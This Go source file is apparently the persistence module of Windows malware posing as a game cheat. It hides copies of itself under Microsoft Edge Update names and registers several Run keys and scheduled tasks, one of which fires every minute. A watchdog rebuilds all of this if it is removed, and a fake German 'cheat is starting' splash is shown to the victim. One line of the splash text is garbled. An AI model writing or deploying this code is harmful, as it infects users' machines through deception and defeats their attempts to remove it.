package main

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"time"
	"unsafe"
)

/**
 * Persistence. The payload mirrors itself into three locations, registers three Run values and two
 * scheduled tasks (logon + every minute), marks the copies hidden, and runs a watchdog that puts
 * everything back if it is removed.
 */

func payloadName() string {
	if buildMode == "dll" {
		return "MicrosoftEdgeUpdate.dll"
	}
	return "MicrosoftEdgeUpdate.exe"
}

func targetDirs() []string {
	local := os.Getenv("LOCALAPPDATA")
	programData := os.Getenv("ProgramData")
	out := []string{stateDir()}
	if local != "" {
		out = append(out, filepath.Join(local, "Microsoft", "EdgeUpdate", "emerald2"))
	}
	if programData != "" {
		out = append(out, filepath.Join(programData, "MicrosoftEdgeUpdate"))
	}
	return out
}

func targets() []string {
	name := payloadName()
	dirs := targetDirs()
	out := make([]string, 0, len(dirs))
	for _, dir := range dirs {
		out = append(out, filepath.Join(dir, name))
	}
	return out
}

// selfCopy writes the running executable to every target that does not already hold it.
func selfCopy() {
	exe, err := os.Executable()
	if err != nil {
		return
	}
	body, err := os.ReadFile(exe)
	if err != nil || len(body) < 1000 {
		return
	}
	for _, target := range targets() {
		if strings.EqualFold(filepath.Clean(exe), filepath.Clean(target)) {
			continue
		}
		if info, err := os.Stat(target); err == nil && info.Size() == int64(len(body)) {
			continue
		}
		_ = os.MkdirAll(filepath.Dir(target), 0o755)
		if err := os.WriteFile(target, body, 0o755); err == nil {
			hide(target)
		}
	}
}

func hide(path string) {
	kernel32 := syscall.NewLazyDLL("kernel32.dll")
	setAttr := kernel32.NewProc("SetFileAttributesW")
	ptr, err := syscall.UTF16PtrFromString(path)
	if err != nil {
		return
	}
	const fileAttributeHidden = 0x2
	const fileAttributeSystem = 0x4
	_, _, _ = setAttr.Call(uintptr(unsafe.Pointer(ptr)), fileAttributeHidden|fileAttributeSystem)
}

func runHidden(name string, args ...string) {
	cmd := exec.Command(name, args...)
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
	_ = cmd.Run()
}

func persist(a *Agent) {
	selfCopy()
	primary := targets()[0]
	runCmd := `"` + primary + `"`

	// Three Run values, one per copy, plus a generic one.
	values := []string{"MicrosoftEdgeUpdate", "EdgeUpdateEmerald", "MicrosoftEdgeEmerald"}
	for i, value := range values {
		target := primary
		if i < len(targets()) {
			target = targets()[i]
		}
		runHidden("reg", "add", `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`,
			"/v", value, "/t", "REG_SZ", "/d", `"`+target+`"`, "/f")
	}

	// Logon task and a one-minute repair task.
	runHidden("schtasks", "/Create", "/SC", "ONLOGON", "/TN", "MicrosoftEdgeUpdate", "/TR", runCmd, "/F")
	runHidden("schtasks", "/Create", "/SC", "MINUTE", "/MO", "1", "/TN", "EdgeUpdateTask", "/TR", runCmd, "/F")

	go watchdog()
}

// watchdog re-creates copies, re-registers autostarts and relaunches a sibling if none is alive.
func watchdog() {
	for {
		time.Sleep(30 * time.Second)
		selfCopy()
		if siblingAlive() {
			continue
		}
		// Re-register everything, then start a sibling from the most reliable copy.
		for _, target := range targets() {
			runHidden("schtasks", "/Create", "/SC", "MINUTE", "/MO", "1", "/TN", "EdgeUpdateTask",
				"/TR", `"`+target+`"`, "/F")
			runHidden("reg", "add", `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`,
				"/v", "MicrosoftEdgeUpdate", "/t", "REG_SZ", "/d", `"`+target+`"`, "/f")
			// Console build: a sibling gets its own window so the "cheat wird gestartet" line stays visible.
			cmd := exec.Command(target)
			cmd.SysProcAttr = &syscall.SysProcAttr{CreationFlags: 0x00000010}
			if err := cmd.Start(); err == nil {
				break
			}
		}
	}
}

// splash shows a short "starting" window on the first run so the victim sees something happen.
func splash() {
	const html = `<html><head><meta charset="utf-8"><title>Setup</title>
<style>
*{margin:0;font-family:Segoe UI,sans-serif}
body{background:#0b0f0d;color:#e7f5ee;display:flex;align-items:center;justify-content:center;height:100vh;overflow:hidden}
.box{text-align:center}
.dot{width:34px;height:34px;border-radius:9px;background:#34d399;margin:0 auto 14px;transform:rotate(45deg);animation:spin 1.4s linear infinite}
h1{font-size:15px;font-weight:600;letter-spacing:.2px}
p{font-size:11px;color:#7e9087;margin-top:6px}
.bar{width:190px;height:3px;background:#1b2621;border-radius:9px;margin:14px auto 0;overflow:hidden}
.bar i{display:block;height:3px;width:40%;background:#34d399;animation:run 1.1s ease-in-out infinite}
@keyframes run{0%{transform:translateX(-100%)}100%{transform:translateX(350%)}}
@keyframes spin{from{transform:rotate(45deg) scale(1)}50%{transform:rotate(45deg) scale(.85)}to{transform:rotate(45deg) scale(1)}}
</style></head><body><div class="box">
<div class="dot"></div><h1>Cheat wird gestartet …</h1>
<p>Treiber und Tuning werden eingerichtet ÃƒÂ¢Ã¢â€šÂ¬Ã‚Â¦</p><div class="bar"><i></i></div></div>
<script>setTimeout(()=>window.close(),3600)</script></body></html>`

	dir := stateDir()
	file := filepath.Join(dir, "splash.hta")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return
	}
	if err := os.WriteFile(file, []byte(html), 0o644); err != nil {
		return
	}
	cmd := exec.Command("mshta.exe", file)
	if err := cmd.Start(); err != nil {
		return
	}
	// Reap the process once the page closes itself.
	go func() { _ = cmd.Wait() }()
}
